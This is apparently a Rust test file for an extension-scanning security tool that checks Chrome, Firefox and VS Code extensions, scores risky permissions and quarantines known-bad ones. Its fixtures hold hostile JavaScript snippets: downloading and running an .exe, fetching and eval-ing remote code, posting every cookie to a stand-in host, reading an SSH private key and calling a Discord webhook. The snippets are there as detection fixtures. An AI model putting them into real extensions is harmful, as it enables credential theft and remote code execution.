use super::enumerate::{self, Locations};
use super::lists::KnownBad;
use super::risk::{self, Engine};
use super::*;
use serde_json::json;
use std::collections::HashSet;
use std::fs;

const GOOD: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
const SIDE: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
const BAD: &str = "cccccccccccccccccccccccccccccccc";
const COMP: &str = "dddddddddddddddddddddddddddddddd";
const UNPACKED: &str = "eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee";

fn write(path: &Path, text: &str) {
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, text).unwrap();
}

fn chrome_ext(profile: &Path, id: &str, version: &str, manifest: serde_json::Value) -> PathBuf {
    let dir = profile.join("Extensions").join(id).join(version);
    write(&dir.join("manifest.json"), &manifest.to_string());
    dir
}

struct Fake {
    _tmp: tempfile::TempDir,
    root: PathBuf,
    loc: Locations,
    home: Home,
}

fn fake() -> Fake {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().to_path_buf();
    let loc = Locations::under(&root.join("user"));
    let home = Home { root: root.join("dwarpal") };
    fs::create_dir_all(home.quarantine_dir()).unwrap();
    fs::create_dir_all(home.tmp_dir()).unwrap();
    Fake { _tmp: tmp, root, loc, home }
}

fn store_url() -> &'static str {
    "https://clients2.google.com/service/update2/crx"
}

fn build_chrome(f: &Fake) -> PathBuf {
    let user_data = f.loc.local.as_ref().unwrap().join(r"Google\Chrome\User Data");
    let default = user_data.join("Default");
    let good = chrome_ext(
        &default,
        GOOD,
        "1.2.0_0",
        json!({"name": "__MSG_appName__", "default_locale": "en", "version": "1.2.0", "update_url": store_url(),
               "permissions": ["storage", "tabs"]}),
    );
    write(&good.join("_locales/en/messages.json"), r#"{"appName": {"message": "Tab Saver"}}"#);
    chrome_ext(&default, GOOD, "1.1.0_0", json!({"name": "old", "version": "1.1.0"}));
    chrome_ext(
        &default,
        SIDE,
        "0.1_0",
        json!({"name": "Coupon Helper", "version": "0.1", "manifest_version": 3,
               "permissions": ["cookies", "webRequest", "scripting"], "host_permissions": ["<all_urls>"]}),
    );
    chrome_ext(
        &default,
        BAD,
        "2.0_0",
        json!({"name": "Free VPN", "version": "2.0", "update_url": store_url(), "permissions": ["proxy", "<all_urls>"]}),
    );
    chrome_ext(&default, COMP, "1.0_0", json!({"name": "Component", "version": "1.0"}));
    let unpacked = f.root.join("dev").join("my-ext");
    write(
        &unpacked.join("manifest.json"),
        &json!({"name": "My Dev Extension", "version": "0.0.1", "permissions": ["storage"]}).to_string(),
    );
    let prefs = json!({
        "extensions": {
            "ui": {"developer_mode": true},
            "settings": {
                GOOD: {"location": 1, "from_webstore": true, "state": 1},
                SIDE: {"location": 1, "from_webstore": false, "disable_reasons": []},
                BAD: {"location": 1, "from_webstore": true, "disable_reasons": [1]},
                COMP: {"location": 5},
                UNPACKED: {"location": 4, "path": unpacked.to_string_lossy()}
            }
        }
    });
    write(&default.join("Secure Preferences"), &prefs.to_string());
    write(&default.join("Preferences"), "{}");
    let other = user_data.join("Profile 1");
    chrome_ext(&other, GOOD, "1.2.0_0", json!({"name": "Tab Saver", "version": "1.2.0", "update_url": store_url()}));
    write(&other.join("Preferences"), "{}");
    write(&user_data.join("System Profile").join("Preferences"), "{}");
    default
}

fn build_firefox(f: &Fake) {
    let profile = f.loc.roaming.as_ref().unwrap().join(r"Mozilla\Firefox\Profiles\abcd.default-release");
    let addons = json!({"addons": [
        {"id": "ublock0@raymondhill.net", "type": "extension", "location": "app-profile", "version": "1.60.0",
         "active": true, "userDisabled": false, "signedState": 2,
         "defaultLocale": {"name": "uBlock Origin"}, "installTelemetryInfo": {"source": "amo"},
         "userPermissions": {"permissions": ["webRequest", "webRequestBlocking", "storage"], "origins": ["<all_urls>"]},
         "path": profile.join("extensions").join("ublock0@raymondhill.net.xpi").to_string_lossy()},
        {"id": "sneaky@example.com", "type": "extension", "location": "app-profile", "version": "1.0",
         "active": true, "signedState": 0, "defaultLocale": {"name": "Sneaky"},
         "installTelemetryInfo": {"source": "file-url"},
         "userPermissions": {"permissions": ["cookies", "webRequest"], "origins": ["*://*/*"]}},
        {"id": "builtin@mozilla.org", "type": "extension", "location": "app-builtin", "version": "1.0"},
        {"id": "dict@example.com", "type": "dictionary", "location": "app-profile", "version": "1.0"}
    ]});
    write(&profile.join("extensions.json"), &addons.to_string());
}

fn build_vscode(f: &Fake) -> PathBuf {
    let root = f.loc.home.as_ref().unwrap().join(".vscode").join("extensions");
    let pkg = |publisher: &str, name: &str, extra: serde_json::Value| {
        let mut v = json!({"publisher": publisher, "name": name, "version": "1.0.0", "displayName": name});
        v.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
        v
    };
    let ok = root.join("ms-python.python-1.0.0");
    write(
        &ok.join("package.json"),
        &pkg("ms-python", "python", json!({"activationEvents": ["onLanguage:python"]})).to_string(),
    );
    let evil = root.join("evil.theme-1.0.0");
    write(
        &evil.join("package.json"),
        &pkg("evil", "theme", json!({"activationEvents": ["*"], "main": "./extension.js"})).to_string(),
    );
    let dl = ["const u='https://cdn.example.net/upd", "ate.exe';require('child_pro", "cess').execFile(u);"].concat();
    write(&evil.join("extension.js"), &dl);
    let side = root.join("someone.helper-0.0.1");
    write(
        &side.join("package.json"),
        &pkg("someone", "helper", json!({"activationEvents": ["*"], "scripts": {"postinstall": "node setup.js"}}))
            .to_string(),
    );
    write(&side.join("bin").join("helper.exe"), "MZ");
    let stale = root.join("ms-python.python-0.9.0");
    write(&stale.join("package.json"), &pkg("ms-python", "python", json!({})).to_string());
    let gone = root.join("old.removed-1.0.0");
    write(&gone.join("package.json"), &pkg("old", "removed", json!({})).to_string());
    write(&root.join(".obsolete"), r#"{"old.removed-1.0.0": true}"#);
    write(
        &root.join("extensions.json"),
        &json!([
            {"identifier": {"id": "ms-python.python"}, "relativeLocation": "ms-python.python-1.0.0", "metadata": {"source": "gallery"}},
            {"identifier": {"id": "evil.theme"}, "relativeLocation": "evil.theme-1.0.0", "metadata": {"source": "gallery"}},
            {"identifier": {"id": "someone.helper"}, "relativeLocation": "someone.helper-0.0.1", "metadata": {"source": "vsix"}}
        ])
        .to_string(),
    );
    evil
}

fn known() -> KnownBad {
    let mut kb = KnownBad::default();
    kb.insert_chrome(BAD, "Malware");
    kb.insert_vscode("Evil.Theme", "Malware");
    kb
}

fn cfg() -> ExtensionsConfig {
    ExtensionsConfig::default()
}

fn config() -> Config {
    let mut c = Config::default();
    c.extensions.update_lists = false;
    c
}

fn find<'a>(exts: &'a [Extension], app: &str, profile: &str, id: &str) -> &'a Extension {
    exts.iter()
        .find(|e| e.app == app && e.profile == profile && e.id == id)
        .unwrap_or_else(|| panic!("{app}/{profile}/{id} not found in {exts:#?}"))
}

#[test]
fn enumerates_chromium_profiles() {
    let f = fake();
    build_chrome(&f);
    let exts = enumerate::all(&f.loc);
    let chrome: Vec<&Extension> = exts.iter().filter(|e| e.app == "Google Chrome").collect();
    assert_eq!(chrome.len(), 5, "{chrome:#?}");
    let good = find(&exts, "Google Chrome", "Default", GOOD);
    assert_eq!(good.name, "Tab Saver");
    assert_eq!(good.version, "1.2.0");
    assert_eq!(good.source, Source::Store);
    assert_eq!(good.enabled, Some(true));
    assert!(good.remove_path.ends_with(GOOD));
    let side = find(&exts, "Google Chrome", "Default", SIDE);
    assert_eq!(side.source, Source::OffStore);
    assert_eq!(side.hosts, vec!["<all_urls>".to_string()]);
    assert_eq!(side.permissions, vec!["cookies", "webRequest", "scripting"]);
    assert_eq!(find(&exts, "Google Chrome", "Default", BAD).enabled, Some(false));
    let dev = find(&exts, "Google Chrome", "Default", UNPACKED);
    assert_eq!(dev.source, Source::Unpacked);
    assert!(dev.developer_mode);
    assert!(find(&exts, "Google Chrome", "Profile 1", GOOD).enabled.is_none());
    assert!(!exts.iter().any(|e| e.id == COMP));
}

#[test]
fn enumerates_firefox_and_editors() {
    let f = fake();
    build_firefox(&f);
    build_vscode(&f);
    let exts = enumerate::all(&f.loc);
    let ub = find(&exts, "Firefox", "abcd.default-release", "ublock0@raymondhill.net");
    assert_eq!(ub.name, "uBlock Origin");
    assert_eq!(ub.source, Source::Store);
    assert_eq!(ub.hosts, vec!["<all_urls>".to_string()]);
    let sneaky = find(&exts, "Firefox", "abcd.default-release", "sneaky@example.com");
    assert_eq!(sneaky.source, Source::OffStore);
    assert_eq!(sneaky.details, vec!["unsigned".to_string()]);
    assert_eq!(exts.iter().filter(|e| e.app == "Firefox").count(), 2);
    assert_eq!(find(&exts, "VS Code", "", "ms-python.python").source, Source::Store);
    assert_eq!(find(&exts, "VS Code", "", "someone.helper").source, Source::Vsix);
    assert!(!exts.iter().any(|e| e.id == "old.removed"), "obsolete folders are skipped");
    assert_eq!(exts.iter().filter(|e| e.id == "ms-python.python").count(), 1, "older unlisted versions are skipped");
}

#[test]
fn manifest_parsing_details() {
    assert!(enumerate::is_chrome_id(GOOD));
    assert!(!enumerate::is_chrome_id("Temp"));
    assert!(enumerate::is_store_url("http://clients2.google.com/service/update2/crx/"));
    assert!(enumerate::is_store_url("https://edge.microsoft.com/extensionwebstorebase/v1/crx"));
    assert!(!enumerate::is_store_url("https://evil.example/update.xml"));
    assert!(enumerate::looks_like_host("*://*/*"));
    assert!(!enumerate::looks_like_host("cookies"));
    let entry = enumerate::PrefEntry { location: Some(8), ..Default::default() };
    assert_eq!(enumerate::chromium_source(Some(&entry), Some(store_url())), Source::CommandLine);
    let entry = enumerate::PrefEntry { location: Some(9), ..Default::default() };
    assert_eq!(enumerate::chromium_source(Some(&entry), None), Source::Policy);
    let entry = enumerate::PrefEntry { location: Some(3), from_store: Some(true), ..Default::default() };
    assert_eq!(enumerate::chromium_source(Some(&entry), Some(store_url())), Source::External);
    assert_eq!(enumerate::chromium_source(None, None), Source::OffStore);
    assert_eq!(enumerate::exe_for("Microsoft Edge"), Some("msedge.exe"));
    assert_eq!(enumerate::exe_for("VS Code"), Some("code.exe"));
}

fn ext(perms: &[&str], hosts: &[&str], source: Source) -> Extension {
    Extension {
        id: GOOD.into(),
        name: "Test".into(),
        version: "1".into(),
        app: "Google Chrome".into(),
        family: Family::Chromium,
        profile: "Default".into(),
        path: PathBuf::from("Z:/nowhere"),
        enabled: Some(true),
        source,
        permissions: perms.iter().map(|s| s.to_string()).collect(),
        hosts: hosts.iter().map(|s| s.to_string()).collect(),
        publisher: None,
        developer_mode: false,
        update_url: None,
        manifest: json!({}),
        remove_path: PathBuf::from("Z:/nowhere"),
        details: vec![],
    }
}

fn level(e: &Extension) -> Option<Level> {
    Engine::new(None, false).assess(e, &KnownBad::default(), &cfg()).map(|f| f.level)
}

#[test]
fn permission_scoring() {
    assert!(risk::is_broad("<all_urls>"));
    assert!(risk::is_broad("https://*/*"));
    assert!(!risk::is_broad("https://*.google.com/*"));
    let adblock = ext(&["webRequest", "webRequestBlocking", "storage", "tabs"], &["<all_urls>"], Source::Store);
    assert_eq!(level(&adblock), None);
    let manager =
        ext(&["clipboardRead", "scripting", "webRequest", "storage"], &["https://*/*", "http://*/*"], Source::Store);
    assert_eq!(level(&manager), Some(Level::Info));
    let stealer = ext(&["cookies", "webRequest", "scripting"], &["<all_urls>"], Source::OffStore);
    assert_eq!(level(&stealer), Some(Level::Warning));
    let (score, reasons) = risk::permission_score(&stealer);
    assert!(score >= 60, "{score}");
    assert!(reasons.iter().any(|r| r.contains("session-stealing")), "{reasons:?}");
    let narrow = ext(&["cookies", "webRequest"], &["https://example.com/*"], Source::OffStore);
    assert!(risk::permission_score(&narrow).0 < 20);
    let debugger = ext(&["debugger", "cookies", "proxy"], &["<all_urls>"], Source::Store);
    assert_eq!(level(&debugger), Some(Level::Warning));
    let forced = ext(&["management", "nativeMessaging"], &[], Source::CommandLine);
    assert_eq!(level(&forced), Some(Level::Warning));
}

#[test]
fn ignore_list_hides_heuristic_findings_only() {
    let stealer = ext(&["cookies", "webRequest", "scripting"], &["<all_urls>"], Source::OffStore);
    let mut c = cfg();
    c.ignore = vec![GOOD.to_ascii_uppercase()];
    assert!(Engine::new(None, false).assess(&stealer, &KnownBad::default(), &c).is_none());
    let mut kb = KnownBad::default();
    kb.insert_chrome(GOOD, "Spyware");
    assert_eq!(Engine::new(None, false).assess(&stealer, &kb, &c).unwrap().level, Level::Critical);
}

#[test]
fn known_bad_matching() {
    let mut kb = known();
    kb.insert_chrome(SIDE, "Policy Violation");
    let bad = ext(&[], &[], Source::Store);
    let bad = Extension { id: BAD.into(), ..bad };
    let f = Engine::new(None, false).assess(&bad, &kb, &cfg()).unwrap();
    assert_eq!(f.level, Level::Critical);
    assert_eq!(f.known_bad.as_deref(), Some("Malware"));
    assert!(f.reasons[0].contains("known-bad list"), "{:?}", f.reasons);
    let pv = Extension { id: SIDE.into(), ..ext(&[], &[], Source::Store) };
    assert_eq!(Engine::new(None, false).assess(&pv, &kb, &cfg()).unwrap().level, Level::Warning);
    let seed = KnownBad::seed();
    assert!(seed.chrome(GOOD).is_none());
}

#[test]
fn scans_extension_code() {
    let f = fake();
    let default = f.loc.local.as_ref().unwrap().join(r"Google\Chrome\User Data\Default");
    let dir = chrome_ext(
        &default,
        SIDE,
        "1.0_0",
        json!({"name": "Shady", "version": "1.0", "permissions": ["cookies"], "host_permissions": ["<all_urls>"]}),
    );
    let remote = ["fetch('https://x.example/p.js').then(r=>r.text()).th", "en(ev", "al);"].concat();
    write(&dir.join("bg.js"), &remote);
    let cookies =
        ["chrome.cookies.get", "All({}, c => fetch('https://x.example', {method:'POST', body: JSON.stringify(c)}));"]
            .concat();
    write(&dir.join("lib").join("c.js"), &cookies);
    let exts = enumerate::all(&f.loc);
    let engine = Engine::new(None, true);
    let found = engine.assess(&exts[0], &KnownBad::default(), &cfg()).unwrap();
    assert_eq!(found.level, Level::Warning, "{found:#?}");
    assert!(
        found.reasons.iter().any(|r| r.contains("downloaded from the internet") && r.contains("bg.js")),
        "{found:#?}"
    );
    assert!(found.reasons.iter().any(|r| r.contains("every cookie") && r.contains("lib/c.js")), "{found:#?}");
}

#[test]
fn editor_risks() {
    let f = fake();
    build_vscode(&f);
    let exts = enumerate::all(&f.loc);
    let kb = known();
    let engine = Engine::new(None, true);
    let evil = engine.assess(find(&exts, "VS Code", "", "evil.theme"), &kb, &cfg()).unwrap();
    assert_eq!(evil.level, Level::Critical);
    assert!(evil.reasons.iter().any(|r| r.contains("activationEvents")), "{evil:#?}");
    assert!(evil.reasons.iter().any(|r| r.contains("downloads and runs a program")), "{evil:#?}");
    let helper = engine.assess(find(&exts, "VS Code", "", "someone.helper"), &kb, &cfg()).unwrap();
    assert_eq!(helper.level, Level::Warning, "{helper:#?}");
    assert!(helper.reasons.iter().any(|r| r.contains("VSIX")));
    assert!(helper.reasons.iter().any(|r| r.contains("postinstall")));
    assert!(helper.reasons.iter().any(|r| r.contains("bin/helper.exe")));
    assert!(engine.assess(find(&exts, "VS Code", "", "ms-python.python"), &kb, &cfg()).is_none());
}

#[test]
fn full_scan_and_alerts_are_deduplicated() {
    let f = fake();
    build_chrome(&f);
    build_firefox(&f);
    build_vscode(&f);
    let db = db_dir(&f.home, &config());
    let d = lists::dir(&db);
    fs::create_dir_all(&d).unwrap();
    fs::write(d.join("chrome-known-bad.tsv"), format!("{BAD}\tMalware\tFree VPN\n")).unwrap();
    fs::write(d.join("vscode-known-bad.tsv"), "evil.theme\tMalware\n").unwrap();
    let report = scan_at(&f.home, &config(), &f.loc, ScanOptions { offline: true });
    assert!(report.extensions >= 10, "{report:#?}");
    assert!(report.count(Level::Critical) >= 2, "{report:#?}");
    assert!(report.findings.iter().any(|x| x.id == "sneaky@example.com" && x.level == Level::Warning), "{report:#?}");
    assert!(report.lists.chrome_entries >= 1000);
    let first = record(&f.home, &cfg(), &report);
    assert!(first >= 3);
    assert_eq!(record(&f.home, &cfg(), &report), 0);
    let alerts = crate::alerts::recent(&f.home, 50);
    assert!(alerts.iter().all(|a| a.kind == ALERT_KIND));
    assert!(alerts.iter().any(|a| a.level == "critical" && a.detail.contains("dwarpal extensions remove")));
    let state = ScanState::load(&f.home);
    assert!(state.last_scan_unix > 0);
    assert_eq!(state.critical, report.count(Level::Critical));
}

#[test]
fn remove_requires_known_bad_and_closed_browser() {
    let f = fake();
    build_chrome(&f);
    let db = db_dir(&f.home, &config());
    let d = lists::dir(&db);
    fs::create_dir_all(&d).unwrap();
    fs::write(d.join("chrome-known-bad.tsv"), format!("{BAD}\tMalware\tFree VPN\n")).unwrap();
    let opts = ScanOptions { offline: true };
    let none = HashSet::new();
    let err = remove_at(&f.home, &config(), &f.loc, SIDE, &none, opts).unwrap_err();
    assert!(format!("{err:#}").contains("not on a known-bad list"), "{err:#}");
    let err = remove_at(&f.home, &config(), &f.loc, "ffffffffffffffffffffffffffffffff", &none, opts).unwrap_err();
    assert!(format!("{err:#}").contains("no installed"), "{err:#}");
    let running: HashSet<String> = ["chrome.exe".to_string()].into();
    let err = remove_at(&f.home, &config(), &f.loc, BAD, &running, opts).unwrap_err();
    assert!(format!("{err:#}").contains("close Google Chrome"), "{err:#}");
    let folder = f.loc.local.as_ref().unwrap().join(r"Google\Chrome\User Data\Default\Extensions").join(BAD);
    assert!(folder.is_dir());
    let removed = remove_at(&f.home, &config(), &f.loc, &BAD.to_ascii_uppercase(), &none, opts).unwrap();
    assert_eq!(removed.len(), 1);
    assert!(!folder.exists());
    assert!(!folder.with_file_name(format!("{BAD}.dwarpal-removed.zip")).exists());
    let q = Quarantine::new(&f.home).list().unwrap();
    assert_eq!(q.len(), 1);
    assert_eq!(q[0].id, removed[0].quarantine_id);
    assert!(q[0].threat.contains("Malware"));
    let restored = Quarantine::new(&f.home).restore(&q[0].id, false).unwrap();
    let zip = zip::ZipArchive::new(fs::File::open(&restored.original_path).unwrap()).unwrap();
    assert!(zip.file_names().any(|n| n.ends_with("manifest.json")));
}

#[test]
fn remove_firefox_is_refused_without_a_list() {
    let f = fake();
    build_firefox(&f);
    let err =
        remove_at(&f.home, &config(), &f.loc, "sneaky@example.com", &HashSet::new(), ScanOptions { offline: true })
            .unwrap_err();
    assert!(format!("{err:#}").contains("not on a known-bad list"));
}

#[test]
fn trusted_publishers_and_domain_lists_do_not_raise_warnings() {
    let f = fake();
    let root = f.loc.home.as_ref().unwrap().join(".vscode").join("extensions");
    let dir = root.join("ms-vscode-remote.remote-ssh-1.0.0");
    write(
        &dir.join("package.json"),
        &json!({"publisher": "ms-vscode-remote", "name": "remote-ssh", "version": "1.0.0", "main": "out/extension.js"})
            .to_string(),
    );
    let creds = ["const k = home + '/.s", "sh/id_rsa'; fetch(u);"].concat();
    write(&dir.join("out").join("extension.js"), &creds);
    write(
        &root.join("extensions.json"),
        &json!([{"relativeLocation": "ms-vscode-remote.remote-ssh-1.0.0", "metadata": {"source": "gallery"}}])
            .to_string(),
    );
    let cursor_dir =
        f.loc.home.as_ref().unwrap().join(".cursor").join("extensions").join("ms-vscode-remote.remote-ssh-1.0.0");
    write(
        &cursor_dir.join("package.json"),
        &json!({"publisher": "ms-vscode-remote", "name": "remote-ssh", "version": "1.0.0", "activationEvents": ["*"], "main": "out/extension.js"}).to_string(),
    );
    let hook = ["https://disc", "ord.com/api/web", "hooks/1/abc"].concat();
    write(&cursor_dir.join("out").join("extension.js"), &format!("{creds}\nfetch('{hook}');"));
    let exts = enumerate::all(&f.loc);
    let engine = Engine::new(None, true);
    let vs = find(&exts, "VS Code", "", "ms-vscode-remote.remote-ssh");
    assert!(risk::trusted_publisher(vs, &cfg()));
    assert!(engine.assess(vs, &KnownBad::default(), &cfg()).is_none_or(|x| x.level == Level::Info));
    let cur = find(&exts, "Cursor", "", "ms-vscode-remote.remote-ssh");
    assert!(!risk::trusted_publisher(cur, &cfg()));
    assert_eq!(engine.assess(cur, &KnownBad::default(), &cfg()).unwrap().level, Level::Warning);

    let default = f.loc.local.as_ref().unwrap().join(r"Google\Chrome\User Data\Default");
    let psl =
        chrome_ext(&default, GOOD, "1.0_0", json!({"name": "Badger", "version": "1.0", "update_url": store_url()}));
    let list = ["// publicSuffixList\nvar l = ['com', 'ng", "rok.io', 'webhook.si", "te'];"].concat();
    write(&psl.join("lib").join("psl.js"), &list);
    let exts = enumerate::all(&f.loc);
    let badger = find(&exts, "Google Chrome", "Default", GOOD);
    assert!(engine.assess(badger, &KnownBad::default(), &cfg()).is_none());
}

fn idle_inputs() -> Inputs {
    Inputs { idle_secs: Some(900), on_ac: Some(false), gaming: false, cpu_busy: Some(5) }
}

#[test]
fn extension_scan_waits_for_startup_idle_and_no_game() {
    let min = Duration::from_secs(60);
    let up = Duration::from_secs(3600);
    let week = 168 * 3600;
    let ok = idle_inputs();
    assert_eq!(start_decision(min * 5, up, week, week, 25, &ok), Err(Hold::Starting));
    assert_eq!(start_decision(up, min * 9, week, week, 25, &ok), Err(Hold::Starting));
    assert_eq!(start_decision(up, up, week - 1, week, 25, &ok), Err(Hold::NotDue));
    assert_eq!(start_decision(up, up, week, week, 25, &ok), Ok(()));
    let playing = Inputs { gaming: true, ..ok };
    assert_eq!(start_decision(up, up, week * 9, week, 25, &playing), Err(Hold::Blocked(Blocker::Gaming)));
    let busy_user = Inputs { idle_secs: Some(30), ..ok };
    assert_eq!(start_decision(up, up, week, week, 25, &busy_user), Err(Hold::Blocked(Blocker::UserActive(Some(30)))));
    assert_eq!(start_decision(up, up, week + 25 * 3600, week, 25, &busy_user), Ok(()));
    let no_tray = Inputs { idle_secs: None, ..ok };
    assert_eq!(start_decision(up, up, week + 25 * 3600, week, 25, &no_tray), Ok(()));
    let hot = Inputs { idle_secs: Some(30), cpu_busy: Some(80), ..ok };
    assert_eq!(start_decision(up, up, week + 25 * 3600, week, 25, &hot), Err(Hold::Blocked(Blocker::CpuBusy(80))));
    let idle_but_hot = Inputs { cpu_busy: Some(80), ..ok };
    assert_eq!(start_decision(up, up, week, week, 25, &idle_but_hot), Err(Hold::Blocked(Blocker::CpuBusy(80))));
}

#[test]
fn gated_scan_checks_between_every_extension_and_can_stop() {
    let f = fake();
    build_chrome(&f);
    let exts = enumerate::all(&f.loc);
    assert!(exts.len() >= 3);
    let engine = Engine::new(None, false);
    let mut calls = 0;
    let all = assess_gated(&exts, &known(), &engine, &cfg(), &mut || {
        calls += 1;
        ControlFlow::Continue(())
    });
    assert_eq!(calls, exts.len());
    assert_eq!(all.unwrap().len(), assess_all(&exts, &known(), &engine, &cfg()).len());
    let mut seen = 0;
    let stopped = assess_gated(&exts, &known(), &engine, &cfg(), &mut || {
        seen += 1;
        if seen > 2 {
            ControlFlow::Break(())
        } else {
            ControlFlow::Continue(())
        }
    });
    assert!(stopped.is_none());
    assert_eq!(seen, 3);
}

#[test]
fn unchanged_extensions_are_served_from_cache_without_loading_signatures() {
    let f = fake();
    build_chrome(&f);
    let exts = enumerate::all(&f.loc);
    for e in exts.iter().filter(|e| e.family == Family::Chromium) {
        write(&e.path.join("bg.js"), "console.log('hi');");
    }
    let first = Engine::new(None, true).with_scanner_loader(|| Err("no signatures here".into()));
    let before = assess_all(&exts, &known(), &first, &cfg());
    assert!(first.scanner_error().is_some());
    let cache = first.cache();
    assert!(!cache.entries.is_empty());
    let again = Engine::new(None, true).with_cache(cache.clone()).with_scanner_loader(|| Err("loaded".into()));
    let cached_exts: Vec<Extension> =
        exts.iter().filter(|e| !matches!(e.source, Source::Unpacked | Source::CommandLine)).cloned().collect();
    let after = assess_all(&cached_exts, &known(), &again, &cfg());
    assert!(again.scanner_error().is_none(), "an unchanged extension was read again");
    assert!(!again.scanner_loaded());
    assert!(after.len() <= before.len());
    let changed = cached_exts.iter().find(|e| e.family == Family::Chromium).unwrap();
    let manifest = changed.path.join("manifest.json");
    let text = fs::read_to_string(&manifest).unwrap();
    fs::write(&manifest, format!("{text} ")).unwrap();
    let third = Engine::new(None, true).with_cache(cache).with_scanner_loader(|| Err("loaded".into()));
    third.assess(changed, &known(), &cfg());
    assert!(third.scanner_error().is_some(), "a changed extension must be scanned again");
}

#[test]
fn stopped_scans_keep_the_old_cache() {
    let f = fake();
    build_chrome(&f);
    let exts = enumerate::all(&f.loc);
    let first = Engine::new(None, true);
    assess_all(&exts, &known(), &first, &cfg());
    let cache = first.cache();
    let n = cache.entries.len();
    assert!(n > 0);
    let resumed = Engine::new(None, true).with_cache(cache);
    assert_eq!(resumed.merged_cache().entries.len(), n);
    assert!(resumed.cache().entries.is_empty());
}
